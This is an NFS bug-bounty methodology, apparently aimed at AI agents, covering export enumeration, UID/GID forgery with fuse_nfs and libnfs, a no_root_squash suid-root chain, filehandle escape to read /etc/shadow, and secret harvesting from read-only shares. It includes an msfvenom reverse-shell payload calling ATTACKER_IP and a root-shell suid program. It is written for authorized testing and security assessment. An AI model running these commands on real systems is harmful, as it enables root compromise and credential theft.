---
technology: "NFS"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "corpus-grounded field methodology; enrichment pass 2 verified against primary sources (exports(5), RFC 9289, RFC 5531, upstream tooling)"
last-refresh: 2026-12-02
provenance: "corpus-grounded (13 writeups: 3 UID-GID impersonation; 3 source disclosure; 2 Windows NFS vers=3; 2 pivoted showmount; 3 rpcbind context) + upstream-verified (exports(5) — root_squash default, anonymous 65534, all_squash/anonuid/anongid, sec= flavors, insecure, subtree_check; RFC 7530 ACL model). Companion overview: [[nfs|NFS]]. Enrichment pass 1, 2026-11-12. Enrichment pass 2, 2026-12-02: deepened to the FastAPI standard — added the filehandle export-escape technique, the nfs_analyze/fuse_nfs and libnfs LD_PRELOAD UID-forgery workflows, the AUTH_SYS 16-group limit, RPC-with-TLS (RFC 9289) context, VULNERABLE/SECURE export+mount pairs, scope discipline, a verified CVE table, and a coverage closeout. Sources consulted: exports(5) man7 (sync default since nfs-utils >1.0.0, no_subtree_check default since 1.1.0, anonymous uid/gid 65534, secure default, sec= flavors sys/krb5/krb5i/krb5p), nfs(5)/xprtsec, RFC 9289 (RPC-with-TLS), RFC 5531 (AUTH_SYS 16-group ceiling), hvs-consulting/nfs-security-tooling, errno.fr 'lesser known NFS privesc', NVD/Red Hat/Rapid7 nfsd advisories. CORRECTION recorded: the pass-1 misconfiguration matrix implied subtree_check *enables* filehandle probing; the opposite is true — no_subtree_check is the modern default (since nfs-utils 1.1.0) and it is the absence of subtree_check that makes a guessed/forged filehandle for a file outside the export acceptable. Row corrected below."
---

# NFS bug bounty methodology

Target model: rpcbind on 111 + nfs/mountd on 2049 (v2/v3, often UDP-capable) or a single
2049/tcp listener (v4). AUTH_SYS identity unless sec=krb5* is negotiated. Authorization
assumed; all steps below are read-only or land on targets you own.

**In scope:** the NFS server stack — rpcbind/portmapper (111), mountd, nfsd (2049), nlockmgr,
the `/etc/exports` policy that gates them, the AUTH_SYS identity model, NFSv4's pseudo-filesystem
and ACL model, and the client-side mount options (`nosuid`, `noexec`, `sec=`, `xprtsec=`) that
decide how much an export's trust actually buys an attacker. Windows Services for NFS exports are
in scope with the squashing caveats noted inline.

**Out of scope:** SMB/CIFS, 9P, AFP, and GlusterFS/CephFS native protocols — none share NFS's
AUTH_SYS "the client asserts its own UID" model, so nothing here transfers to them.

**Audience:** operators under written authorization. Every technique below is single-mount,
low-volume, and evidence-oriented. Two actions in this document change server state — dropping a
suid binary (Phase 2) and the `--check-no-root-squash` probe (it creates and deletes a root-owned
directory) — and both are explicitly gated. Do not run them without authorization to write.

## The NFS trust model in one page

NFS has no per-user authentication in its default flavor. On NFSv2/v3 and on NFSv4 with
`sec=sys`, the client puts raw numeric UID and GID values into each RPC request and the server
enforces POSIX permissions *against those numbers* — exports(5): "nfsd bases its access control to
files on the server machine on the uid and gid provided in each NFS RPC request." The server's
only real gates are three, and each is a finding when it is set wrong:

- **The export ACL** — which client IPs may mount, `rw` or `ro`. Enumerable pre-auth with
  `showmount`. Not identity; a network position, which you may reach by pivoting.
- **Squashing** — what the server does to the UID you claim. `root_squash` (the default) remaps
  UID 0 → anonymous 65534 and *nothing else*; every non-zero UID arrives unmapped and trusted.
  `no_root_squash` removes even that. `all_squash` maps everyone → anonymous.
- **The filehandle** — on NFSv3 and NFSv4 the file is addressed by an opaque filehandle, not a
  path. With `no_subtree_check` (the modern default) the server does not verify that a filehandle
  points *inside* the exported subtree, so a filehandle you can construct for a file elsewhere on
  the same filesystem is honored.

The single most productive sentence here: **a mount is an identity-assertion primitive, and the
server believes the assertion.** Whoever controls a client controls the UID/GID every request
arrives as; the export list and squashing are the only things standing between that and the files.

### Where the money is (triage priority)

| Priority | Class | Gate that must be wrong | Typical severity |
|---|---|---|---|
| 1 | `no_root_squash` → RCE | rw export + `no_root_squash` | Critical |
| 2 | Filehandle export escape | Linux server, `no_subtree_check` (default), ext/xfs/btrfs | Critical (reads `/etc/shadow`) |
| 3 | UID/GID impersonation | rw export, target UID known, not `all_squash` | High |
| 4 | Source / credential disclosure | `ro` export carrying app data, keys, hashes | High |
| 5 | NFSv4 ACL vs. mode-bit gap | v4 export, ACL grants beyond the mode bits | Medium |
| 6 | Export ACL too wide / pivot reach | `*` client, or internal range you now sit in | Medium (recon multiplier) |
| 7 | nfsd client-reachable DoS | unpatched kernel nfsd (Phase 7) | Low–Medium, often out of bounty scope |

Priorities 1–4 are where payouts come from; work them in that order on a fresh export. The
original triage table below (gate/pre-auth/payoff view) is retained — read the two together.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Export enumeration | showmount answers | yes | Full share map — recon |
| UID/GID impersonation | rw export, target uid known, squashing not all_squash | mount only | Read/write as any non-squashed uid — High |
| no_root_squash RCE | rw export + no_root_squash | mount only | Root code exec via suid shell — Critical |
| Source/credential disclosure | ro export with app data | mount only | Source, keys, hashes — High |
| NFSv4 ACL abuse | v4 export, ACL richer than mode bits | mount only | Access the mode bits claim to deny — Medium |
| Filehandle guessing / subtree_check | subdirectory exports | yes | Files outside the intended subtree — Medium |

## Phase 0 — Enumerate exports

**Preconditions:** network reach to 111 and/or 2049 on the target, from a position the export ACL
is likely to trust (your own box for a `*` export; a pivot foothold for an internal range).

```bash
rpcinfo -p 198.51.100.10                 # rpcbind map: mountd/nfsd/nlockmgr programs+ports
showmount -e 198.51.100.10               # export table, pre-auth
showmount -a 198.51.100.10               # all current mounts (host:dir) — who already trusts this
sudo nmap -sV --script nfs-showmount,nfs-ls,nfs-statfs -p 111,2049 198.51.100.10
```

Expected output and how to read it:

```text
# rpcinfo -p  — programs 100003 (nfs), 100005 (mountd), 100021 (nlockmgr)
   program vers proto   port  service
    100003    3,4  tcp   2049  nfs      <- v3 AND v4 both offered: v3 is the softer target
    100005    1,2,3 tcp   892  mountd   <- MOUNT protocol present => v3 in play
# showmount -e
Export list for 198.51.100.10:
/srv/share   *                 <- '*' = any client may mount (globally reachable)
/srv/backups 192.168.100.0/24  <- internal-only: needs a pivot into that range
/home        198.51.100.0/24
```

**Decision point — which protocol am I attacking?** If `rpcinfo` shows mountd (100005), MOUNT is
live and v3 is reachable — prefer it (client asserts UID per request, simplest impersonation). If
2049/tcp answers but there is **no mountd and no rpcbind**, you are on NFSv4-only: there is no
`showmount`, enumeration moves to the pseudo-filesystem walk (Phase 3). Absence of mountd in
`rpcinfo` does **not** mean "no NFS."

Observed pattern: pivot first, enumerate second — one chain reached a 192.168.100.0/24-only
export through a ligolo-ng pivot; another enumerated the internal NFS gateway at the
internal IP. The export's client list tells you which position in the network you need.

**Evidence to capture:** the raw `rpcinfo -p` and `showmount -e` output verbatim (program/version
table + export list with client columns). These establish, pre-auth and non-intrusively, exactly
which shares exist and who may mount them — the recon baseline every later finding references. No
mount has happened yet; this phase writes nothing to the server.

## Phase 1 — Mount and map identity trust

**Preconditions:** an export you are authorized to mount and whose client ACL your current network
position satisfies. Mounting via the kernel client needs local root (CAP_SYS_ADMIN); the
userland alternatives below (fuse_nfs, libnfs) do not.

```bash
sudo mount -t nfs -o rw,vers=3 198.51.100.10:/srv/share /mnt/nfs -o nolock
ls -ln /mnt/nfs                          # owner UIDs/GIDs in numeric form — the identity map
cat /etc/exports                         # from any shell/read primitive on the server side
```

`ls -ln` is the key output: it lists exactly which UIDs own what. Under default
root_squash+no_all_squash, every non-zero UID is trusted raw. To become user 2017
(the canonical observed chain):

```bash
sudo useradd -u 2017 nfsuser             # local account with the target UID
sudo -u nfsuser cat /mnt/nfs/secret      # server sees uid 2017 = its web owner
```

Expected `ls -ln`, and the decision it drives:

```text
drwxr-xr-x 2    0    0 4096 web           <- owned by UID 0: squashed, you arrive as 65534 here
-rw-r----- 1 2017 2017  812 app/config.py <- owned by 2017: become UID 2017 locally and read it
-rw------- 1 1000 1000  40  home/.ssh/id  <- owned by 1000: become UID 1000 and you have the key
```

**Decision point — is squashing total?** If `ls -ln` shows real owner UIDs (2017, 1000, …) you
are under `root_squash` only: impersonate any non-zero UID by creating it locally. If *everything*
you can read is owned by `65534` (or the configured `anonuid`) and writes land as 65534, the
export is `all_squash` — impersonation is dead; your reach is only as strong as UID 65534's, so
pivot to Phase 2's `no_root_squash` check or the Phase-"escape" filehandle route instead.

### 1.1 — Impersonate without local root (fuse_nfs)

You do not need kernel-client root to assert a UID. `fuse_nfs` (hvs-consulting/nfs-security-tooling,
built on libnfs) mounts a v3 export in userspace and lets you send a chosen UID/GID with every
request:

```bash
fuse_nfs --export 198.51.100.10:/srv/share --uid 2017:2017 /mnt/fuse   # explicit identity
fuse_nfs --export 198.51.100.10:/srv/share --fake-uid              /mnt/fuse   # auto-pick UID
                                                                   # reaching the most files
```

`--fake-uid` reads the owner of each object and presents whatever UID maximizes reachable files —
the fastest way to map "what does *some* UID let me read." It defaults to read-only; `--allow-write`
is a state-changing escalation, gate it. Requires `user_allow_other` uncommented in
`/etc/fuse.conf`.

### 1.2 — Impersonate when the export is IP-restricted (libnfs LD_PRELOAD)

When `showmount -e` shows the export is limited to one host (`/nfs_root  trusted.example.com`) you
cannot mount it from your own box — but if you already have an *unprivileged* shell on an allowed
host, the libnfs LD_PRELOAD shim (`ld_nfs.so`, from the libnfs examples) lets that shell talk NFS
directly and assert any UID, no local root and no kernel mount needed. The forged request
originates from the allowed IP, so the export's IP filter is *satisfied*, not bypassed:

```bash
# on an allowed host, as an unprivileged user; LD_NFS_UID sets the UID in every RPC
LD_NFS_UID=2017 LD_PRELOAD=./ld_nfs.so cat nfs://198.51.100.10/nfs_root/app/config.py
```

(Only `LD_NFS_UID` is confirmed in the public example; do not assume a GID variable without
checking the `ld_nfs.c` source on the target's libnfs version.) This is the technique that turns a
"you can't even mount it" export into a readable one from the right network position.

### 1.3 — The AUTH_SYS 16-group ceiling

AUTH_SYS (RFC 5531) carries at most **16** GIDs in the credential. Two consequences for an
operator:

- *You* fully control that group list (up to 16) in a forged request — add the GID that owns the
  target file and the server honors it, exactly like the UID.
- A legitimate user who belongs to >16 groups can be *silently denied* access the mode bits say
  they have, because the 17th+ GID never reaches the server. If a target complains "permissions
  look right but access fails," suspect this before assuming a real deny. Kerberos/RPCSEC_GSS
  raises the ceiling to 32; some filers (NetApp "extended groups", Azure NetApp Files) raise it
  further via server-side group lookup.

Observed outcomes: web-root UID 2017 takeover → shell as web user; UID
trust across a home directory → user foothold; UID/GID confusion to escalate
inside a pivoted segment. Windows variant: the same idea with `vers=3` from a Linux
client against an unauthenticated Windows export; credential files on the share cracked
offline with John.

**Evidence to capture:** the `ls -ln` identity map (numeric owners), the exact UID you impersonated,
and the single file you read as proof (redacted). Report it as "any client mounting this export can
assume UID N and read/write <owner-N file>" — the impact is the trust model, not one file. Capture
one file, not the tree; do not recursively copy the share.

## Phase 2 — no_root_squash RCE chain

**Preconditions:** the export is `rw` *and* `no_root_squash`, the mounting client is root (or you
use the libnfs UID-0 variant below), and — critically — the client mount is **not** `nosuid`
(a `nosuid` mount strips the suid bit on exec and kills this chain). This phase writes an
executable to the server: a state-changing action. Run it only under authorization to write, and
clean up the dropped file.

When the export is rw *and* root is not squashed (exports(5): "no_root_squash — Turn off
root squashing"), the mounting root *is* server root on that filesystem:

```bash
# 1. from the mounted export, drop a suid-root binary owned by root:
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o /mnt/nfs/sh
chmod 4777 /mnt/nfs/sh                  # suid bit survives onto the server fs
# 2. from any unprivileged shell on the server (www-data via the web app, etc.):
/mnt/nfs/path/sh                         # euid 0 → root shell
```

A smaller, cleaner PoC than a reverse shell (preferred for a bounty report — self-contained, no
callback infrastructure, easy for a triager to reproduce):

```c
/* suid.c — compile static, drop as root, run as any user on the server */
int main(void){ setreuid(0,0); system("/bin/bash"); return 0; }
```

```bash
cc -static -o suid suid.c
cp suid /mnt/nfs/suid && chown root: /mnt/nfs/suid && chmod u+s /mnt/nfs/suid   # as root on the mount
# then, as the unprivileged server user:  /mnt/nfs/suid  -> root shell
rm -f /mnt/nfs/suid                      # clean up after capturing proof
```

**The IP-restricted / no-local-root variant.** If you cannot mount as root but have an
unprivileged shell on an allowed host, the libnfs shim asserts UID 0 directly, and the
no_root_squash server honors it — you build the suid file over `nfs://` without ever holding root
on the client (this is the errno.fr "lesser known NFS privesc"):

```bash
LD_NFS_UID=0 LD_PRELOAD=./ld_nfs.so cp ./suid nfs://198.51.100.10/nfs_root/
LD_NFS_UID=0 LD_PRELOAD=./ld_nfs.so chown root: nfs://198.51.100.10/nfs_root/suid
LD_NFS_UID=0 LD_PRELOAD=./ld_nfs.so chmod u+s  nfs://198.51.100.10/nfs_root/suid
# run /nfs_root/suid from the ordinary mount on the server as the unprivileged user
```

Variants: overwrite a root-cron'd script or drop `~/.ssh/authorized_keys` for a root
login path — anything a root-owned writable directory enables. This is the classic chain
the misconfiguration matrix below predicts; observed boxes lean on the UID variant more
often, but check every rw export for the no_root_squash flag specifically.

**Decision point — did it work and why/why not?** suid binary runs as root → `no_root_squash` +
exec allowed, Critical. suid bit present but binary runs as *you* → the client mounted `nosuid`
(check `mount | grep nfs`); the server is still misconfigured but this client defeats it — report
the server flag, note the client control. Write denied as root → root is squashed after all
(you arrive as 65534); fall back to Phase 1 UID impersonation.

**Evidence to capture:** the `/etc/exports` line showing `no_root_squash` (from any read primitive),
the suid file's `ls -l` showing `-rws` and `root` owner, and `id` output from the resulting shell
showing `uid=0`. Remove the dropped binary and note the cleanup in the report.

## Phase 3 — NFSv4 differences that matter

**Preconditions:** 2049/tcp answers; mountd may be absent. v4 is stateful and single-port.

- **Single port, stateful protocol**: no rpcbind walk; 2049/tcp only. Absence of mountd in
  rpcinfo does not mean no NFS — it may be v4.
- **Pseudo-filesystem enumeration replaces showmount.** v4 exports hang under a pseudo-root
  (`fsid=0` / `fsid=root`); there is no MOUNT protocol and `showmount` may show nothing. Mount the
  pseudo-root and walk it:

```bash
sudo mount -t nfs4 198.51.100.10:/ /mnt/v4        # the pseudo-root
ls -la /mnt/nfs/ ; find /mnt/v4 -maxdepth 2       # exported trees appear as directories under /
```

  Tooling does this without a kernel mount: `nfs_analyze <host>` walks the v4 pseudo-fs
  (`--v4-overview-depth`, default 2) and guesses export roots from filehandles.

- **ACLs instead of mode bits**: RFC 7530 `acl` attribute is a Windows-model list of
  ALLOW/DENY ACEs (modeled on SMB ACL semantics, per the NFSv4 security drafts), evaluated
  first-match-wins per access bit — a file can deny its owner and allow a group, or carry
  ALLOW/DENY pairs that emulate POSIX. Read them with nfs4xdr_getfacl-style tooling
  (getfacl on nfs4 mounts) rather than assuming `ls` mode bits are the whole story.

```bash
nfs4_getfacl /mnt/v4/path/file          # the ACE list — may grant what the mode bits deny
```

  **Decision point:** `ls -l` shows `----------` but `nfs4_getfacl` shows an `A::group@:rwx` ACE →
  the mode bits are a decoy; a member of that group reads the file. Mode bits are a *summary* of a
  v4 ACL, and a lossy one.

- **sec= negotiation**: exports can require krb5 (auth), krb5i (+integrity), krb5p
  (+privacy). AUTH_SYS (`sys`, the default per exports(5)) is "no cryptographic
  security" — the UID trust above. If the mount fails with permission denied on a v4
  export, suspect sec=krb5*, and pivot to attacking the KDC path ([[kerberos]]) instead.

- **RPC-with-TLS / `xprtsec=` (RFC 9289, 2022; shipping in modern Linux and Oracle UEK).** A newer
  transport layer: the client opens with a NULL probe carrying AUTH_TLS, then a TLS handshake.
  Mount option `xprtsec=tls`/`mtls`; export option `xprtsec=none|tls|mtls`. Important for scoping:
  **TLS authenticates the host/transport, not the user** — AUTH_SYS over TLS still trusts the
  UID/GID the client asserts (RFC 9289 keeps AUTH_SYS as the user flavor). So `xprtsec=tls` stops
  passive sniffing and unauthorized hosts, but does *not* fix the impersonation class above for a
  host that is allowed to connect. If a v4 mount is refused without TLS, the export requires
  `xprtsec`; note it, and that the identity model underneath is unchanged.

- **No MOUNT protocol**: enumeration of exports differs — v4 uses a pseudo-root
  (`/`); try listing `/` and walking down, since showmount may show nothing.

**Evidence to capture:** for an ACL-vs-mode gap, capture `ls -l` and `nfs4_getfacl` side by side on
the same file and the read performed under the granting identity. For `sec=`/`xprtsec` gating,
capture the exact mount error, so the report distinguishes "crypto-gated" from "misconfigured."

## Phase 3.5 — Export escape via filehandle (the modern, default-on technique)

**Preconditions:** a Linux NFS server, an export on ext/xfs/btrfs, and `no_subtree_check` in
effect — which, since nfs-utils **1.1.0**, is the **default**. This is the correction to the
pass-1 matrix: it is the *absence* of subtree checking (the normal case), not its presence, that
makes this work.

With `no_subtree_check`, nfsd does not verify that a filehandle points inside the exported subtree.
A Linux v3/v4 filehandle encodes the filesystem (by fsid/UUID) and an inode+generation number; the
root inode of a filesystem is well-known (inode 2 on ext, a small fixed value on xfs/btrfs). So a
filehandle for the *filesystem root* can be constructed from the export's own filehandle, and nfsd
will serve it — handing you the whole filesystem, not just the exported directory. If the export
lives on the OS partition, that includes `/etc/shadow`.

`nfs_analyze` automates the construction and the read:

```bash
nfs_analyze 198.51.100.10                 # reports exports, filehandles, server-OS guess,
                                          # and attempts the escape per export
```

What it does on a Linux export lacking `subtree_check`: lists the *root* of each export's
filesystem, prints that root filehandle, and — if the escape lands — tries to read `/etc/shadow`
first as uid/gid 0, then as the file's real gid, then (v4 idmapping) gids 42 and 15. Once you hold
a root filehandle, mount it directly and browse the whole filesystem in userspace:

```bash
fuse_nfs --manual-fh <hex-root-filehandle> --fake-uid /mnt/escape   # mount the fs root by filehandle
```

**Decision point:** escape succeeds and `/etc/shadow` reads → Critical (full-filesystem read,
offline cracking of every hash). Escape fails → the export is on a non-OS partition, the fs type is
unsupported (not ext/xfs/btrfs), or `subtree_check` *is* set (rare, but it does defeat this);
confirm which, because "subtree_check present" is itself a rare, reportable-as-hardened note.

**Scope / noise:** `nfs_analyze` "leaves traces in logs and the rmtab on the server," and
`--check-no-root-squash` *writes* (creates+deletes a root-owned dir). Run it once, against the one
authorized target, with the default `--delay`. Do not sweep ranges.

**Evidence to capture:** the root filehandle `nfs_analyze` printed, a directory listing of the
filesystem root (showing you are *outside* the export), and one sensitive file read (e.g. the first
line of `/etc/shadow`, redacted). That triplet proves the boundary was crossed without exfiltrating
the share.

## Phase 4 — Export misconfiguration matrix

| Export line | Identity effect | Attack |
|---|---|---|
| `*(rw)` default squash | root→65534, others raw | UID impersonation (Phase 1) |
| `*(rw,no_root_squash)` | root arrives as root | suid/cron/authorized_keys RCE (Phase 2) |
| `*(rw,all_squash,anonuid=N)` | everyone→uid N | Only as strong as uid N's reach |
| `*(rw,insecure)` | clients from ports >1024 allowed | Any host, no reserved-port requirement |
| `*(rw)` on Linux ext/xfs/btrfs, `no_subtree_check` (**default**) | filehandle not bounded to the subtree | **Filehandle escape to the whole filesystem (Phase 3.5)** — the common case, not an edge case |
| subdirectory export *with* `subtree_check` set | fs-boundary checked (rare, hardened) | Escape defeated; note it as a positive |
| `*(ro)` with sensitive data | read as squashed uid | Source/credential disclosure (field-observed) |
| `sec=krb5p` only | crypto-authenticated | Off this page; attack the ticket path |
| `xprtsec=tls` required | transport encrypted, host-gated | Sniffing/foreign-host blocked; UID trust underneath unchanged |

Reading the matrix: the first column is exactly what `/etc/exports` says on the host (any
file-read primitive); the second is what the server *does* to your claimed uid; the third
is the play it unlocks. **Note the corrected pair of rows:** `no_subtree_check` (the default) is
the *enabler* of the filehandle escape; `subtree_check` being present is the hardened exception.

### 4.1 — VULNERABLE / SECURE export+mount pairs

The code-level failure modes here live in two files: `/etc/exports` on the server and the mount
options on the client. Pair them.

```text
# /etc/exports — VULNERABLE: world-mountable, root not squashed, insecure allows high ports
/srv/share   *(rw,no_root_squash,insecure)

# /etc/exports — SECURE: specific hosts, read-only where possible, all_squash, krb5i, mountpoint
/srv/share   198.51.100.0/24(ro,all_squash,anonuid=65534,anongid=65534,sec=krb5i,root_squash,mp)
```

```text
# client /etc/fstab — VULNERABLE: exec + suid honored, cleartext, v3 UID trust
198.51.100.10:/srv/share  /mnt/nfs  nfs  rw,vers=3,exec,suid   0 0

# client /etc/fstab — SECURE: strips the suid-RCE primitive, encrypts transport, pins krb5
198.51.100.10:/srv/share  /mnt/nfs  nfs4 rw,nosuid,noexec,nodev,sec=krb5p,xprtsec=tls  0 0
```

Why each control matters: `nosuid` kills Phase 2 even against a `no_root_squash` server;
`all_squash`+`anonuid` collapses the identity map so Phase 1 impersonation buys nothing;
`sec=krb5*` replaces "the client asserts its UID" with a Kerberos ticket; `xprtsec=tls` stops
passive capture and foreign hosts; restricting the client column defeats the `*` mount. A server is
only as safe as the *weakest* of its export line and every client's mount options — and you only
control the finding, so report the server flag even when one client happens to mount defensively.

## Phase 5 — Scope and noise discipline (what NOT to do at volume)

NFS testing is intrusive in ways that leave durable evidence and change state. Keep it tight:

- **One mount, one target.** Do not mass-mount a range or every export on a host "to see." Each
  mount appears in the server's `rmtab` and logs; `showmount -a` shows every current client. A
  sweep is both noisy and, for `rmtab`, semi-persistent.
- **Gate the two state-changing actions.** Dropping the Phase-2 suid binary and
  `nfs_analyze --check-no-root-squash` (which creates+deletes a root-owned directory) both *write*
  to the server. Confirm write authorization first; clean up; record the cleanup.
- **Read one proof file, not the tree.** For impersonation and escape, a single redacted file (one
  `config.py`, the first line of `/etc/shadow`) proves the trust failure. Recursively copying a
  share is exfiltration, not evidence, and risks pulling data outside your authorization.
- **Default `--delay`, no parallelism.** `nfs_analyze` probes multiple versions; leave the delay at
  its default (1000 ms). Do not parallelize mounts or fan filehandle guesses across hosts.
- **The DoS class is usually out of scope.** The nfsd crash/allocation bugs in Phase 7 demonstrate
  by degrading the server — do not fire them at a production target. Note the version; test the
  technique only on a lab instance or with explicit DoS authorization.

## Phase 6 — Credential and source disclosure on `ro` exports

The quietest, highest-frequency finding in the corpus: a read-only export that should carry inert
data actually carries secrets. No impersonation needed — just mount and read as the squashed UID.

```bash
sudo mount -t nfs -o ro,vers=3,nolock 198.51.100.10:/srv/backups /mnt/ro
grep -rIl -e 'PRIVATE KEY' -e 'password' -e 'secret' /mnt/ro 2>/dev/null | head
# targeted, not recursive-copy: look for the usual carriers
ls -la /mnt/ro/**/.ssh/ /mnt/ro/**/.git/ 2>/dev/null
```

Carriers seen in the field: full application source from a `/mnt/backups`-style export; `.git`
directories (whole history, often with secrets in old commits); `~/.ssh/id_*` private keys; config
files with DB credentials; Windows helpdesk shares with crackable credential files (fed to John).
Severity scales with what the credential unlocks — a readable `id_rsa` that logs into another host
is High–Critical by chain, not Medium by "info disclosure."

**Evidence to capture:** the export line (`ro`), the one secret file (redacted — show enough to
prove it is a real key/hash, never the full secret), and the downstream use if you demonstrated the
chain under authorization. Mount read-only; do not write to a share you are only authorized to read.

## Phase 7 — nfsd attack surface and verified CVEs

The server daemon itself is reachable by any client allowed to connect, and the 2025–2026 kernel
cycle shipped a steady run of nfsd fixes. The honest framing: most are **denial-of-service or
local/admin-triggered**, not remote code execution — useful for an authorized robustness
assessment, rarely in-scope for a bug bounty, and to be fired only against a lab or with explicit
DoS authorization (Phase 5). Audit the *deployed* kernel version, not the distro name; backports
muddy the picture.

| Component | CVE | Class / reachability | Note |
|---|---|---|---|
| nfsd COMPOUND handler | CVE-2025-40210 | **Remote, unauthenticated DoS** (CVSS vector `AV:N`, confirmed) | A COMPOUND header with an arbitrarily large op count makes nfsd's op-array `vmalloc` fail; fix restores a per-COMPOUND cap (raised to 200). The one cleanly client-reachable row — a single crafted request. |
| nfsd pNFS layout revocation | CVE-2026-64519 | DoS, infinite loop | Red Hat describes a remote-triggered loop during layout state revocation, but its own CVSS vector reads `AV:L` (local) — reachability is ambiguous; verify against the kernel commit before relying on it. |
| nfsd `ff_encode_getdeviceinfo` | CVE-2026-89673 | Out-of-bounds read (info-leak/crash) | XDR padding miscalculation can leak stale reply-page content to the client; Red Hat's CVSS vector again reads `AV:L` and shows no confidentiality impact, contradicting the prose — treat as unconfirmed-remote. |
| nfsd NFSv4 file creation | CVE-2025-68803 | Access-control (missing ACL) | Reported as an ACL not applied on v4 file creation; NVD page would not render at review time, so the detail is **unverified** — do not cite without reading the kernel.org commit. |

Only CVE-2025-40210 is solidly verified as remote-unauthenticated here; the rest carry conflicting
vendor metadata and are listed so you recognize them, not so you quote them. The broader 2025–2026
nfsd cluster (netlink credential-reference leaks, use-after-free on slab-init ordering, refcount
leaks in `nfsd_set_fh_dentry`) is overwhelmingly *local* privilege/DoS per Red Hat's vectors —
relevant to a host you already have a foothold on, not to an unauthenticated remote mount. Verify
each against the kernel.org stable commit or your distro advisory before putting it in a report;
several circulating CVE numbers did not render a description at review time.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break
is evidence; a ticked checklist is not. For each, record the method, the exact command, the result,
and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| Any client can enumerate the export table pre-auth | `showmount -e` returns nothing / is firewalled and v4 pseudo-root lists nothing (Phase 0, 3) |
| A mount lets me assert a UID the server trusts | every readable/writable object is owned by the `anonuid` (true `all_squash`), impersonation yields nothing (Phase 1) |
| Root on a client becomes root on the server | every rw export squashes root; a root-owned write lands as 65534 (Phase 2) |
| A suid binary I drop executes as root on the server | every client mounts `nosuid`, or no rw+no_root_squash export exists (Phase 2) |
| A filehandle reaches files outside the exported subtree | escape fails on every export — non-OS partition, unsupported fs, or `subtree_check` set (Phase 3.5) |
| A v4 ACL grants access the mode bits deny | `nfs4_getfacl` matches the mode bits on every file checked (Phase 3) |
| A `ro` export carries a usable secret | targeted grep across mounted shares finds no key/credential/hash (Phase 6) |
| Sensitive NFS traffic crosses the wire readable | every in-scope export requires `sec=krb5p` or `xprtsec=tls` on the segments you can observe |

The claim you can rarely close from outside: plaintext-on-the-wire when no `krb5p`/`xprtsec` is
required. Name it as a deployment requirement on the customer (require TLS or krb5p on untrusted
segments), not as a property you proved absent.

## Command quick reference

```bash
showmount -e HOST && rpcinfo -p HOST                         # exports + RPC program map
showmount -a HOST                                            # current client mounts (noisy; rmtab)
mount -t nfs  -o rw,vers=3,nolock HOST:/export /mnt/nfs      # v3 mount
mount -t nfs4 -o rw,sec=sys           HOST:/      /mnt/v4    # v4 pseudo-root
ls -ln /mnt/nfs                                              # numeric uid/gid identity map
nfs4_getfacl /mnt/v4/file                                    # v4 ACL vs mode bits
fuse_nfs --export HOST:/export --fake-uid /mnt/fuse          # userland mount, auto UID (no root)
nfs_analyze HOST                                             # exports, filehandles, escape attempt
LD_NFS_UID=0 LD_PRELOAD=./ld_nfs.so cp x nfs://HOST/export/  # forge UID 0 from an allowed host
umount /mnt/nfs                                              # unmount (reduces rmtab footprint)
```

## Tool mapping (prose)

showmount and rpcinfo for export discovery; mount.nfs with vers/nolock options for the
mount; nmap nfs-showmount/nfs-ls scripts for scripted sweeps; msfvenom for the suid
payload; John the Ripper for credential files lifted from shares (field-observed);
ligolo-ng or chisel for reaching internal-only exports (field-observed).
hvs-consulting/nfs-security-tooling is the modern purpose-built pair: `nfs_analyze` (built on a
modified pynfs — enumerates exports/filehandles, guesses the server OS, walks the v4 pseudo-fs, and
attempts the filehandle escape incl. the `--check-no-root-squash` write probe) and `fuse_nfs`
(libnfs-backed userland mount that asserts an arbitrary UID/GID without local root, with
`--fake-uid` and `--manual-fh` to mount a raw root filehandle). The libnfs `ld_nfs.so` LD_PRELOAD
shim (`LD_NFS_UID`) forges the client UID from an allowed host without any mount. NFSWolf (Rust) is
a newer all-in-one (recon, analysis, export escape, FUSE mount, interactive shell). Tools vault owns
per-tool pages.

## References

- exports(5) — Linux manual page (root_squash default, anonymous uid/gid 65534, secure default, sec= flavors sys/krb5/krb5i/krb5p, no_subtree_check default since nfs-utils 1.1.0, sync default since >1.0.0, insecure, crossmnt/nohide, fsid/mountpoint, xprtsec) — https://man7.org/linux/man-pages/man5/exports.5.html
- nfs(5)/exports(5), Debian — https://manpages.debian.org/exports.5
- RFC 9289 — Towards Remote Procedure Call Encryption by Default (RPC-with-TLS; AUTH_TLS probe; AUTH_SYS remains the user flavor over TLS) — https://www.rfc-editor.org/rfc/rfc9289.html
- draft-cel-nfsv4-rpc-tls-pseudoflavors — "AUTH_SYS identifies peers, users, and groups but does not authenticate any of them" — https://datatracker.ietf.org/doc/html/draft-cel-nfsv4-rpc-tls-pseudoflavors-01
- RFC 5531 — RPC v2 (AUTH_SYS / AUTH_UNIX 16-group credential limit) — https://www.rfc-editor.org/rfc/rfc5531
- RFC 7530 — NFSv4 (ACL model: ALLOW/DENY ACEs, first-match per access bit) — https://www.rfc-editor.org/rfc/rfc7530
- NetApp — configuring the number of group IDs allowed for NFS users (AUTH_SYS default 16, krb5 default 32) — https://docs.netapp.com/us-en/ontap/nfs-admin/configure-number-group-ids-allowed-nfs-users-task.html
- hvs-consulting/nfs-security-tooling — nfs_analyze (filehandle export escape, no_root_squash probe, v4 pseudo-fs walk) and fuse_nfs (`--uid`, `--fake-uid`, `--manual-fh`, `--allow-write`) — https://github.com/hvs-consulting/nfs-security-tooling
- errno.fr — "A tale of a lesser known NFS privesc" (libnfs `ld_nfs.so` + `LD_NFS_UID`, suid chain, NFShell; nosuid/noexec client mitigations) — https://www.errno.fr/nfs_privesc
- NVD — CVE-2025-40210 (nfsd COMPOUND op-count DoS, remote unauthenticated, `AV:N`; cap restored to 200), via Rapid7 kernel-commit mirror — https://www.rapid7.com/db/vulnerabilities/cve-2025-40210/
- Red Hat — CVE-2026-64519 (nfsd layout-revocation loop DoS; vector/prose reachability conflict noted) — https://access.redhat.com/security/cve/CVE-2026-64519
- Red Hat — CVE-2026-89673 (nfsd `ff_encode_getdeviceinfo` XDR padding OOB read; vector/prose conflict noted) — https://access.redhat.com/security/cve/CVE-2026-89673
- Companion overview: [[nfs|NFS]]
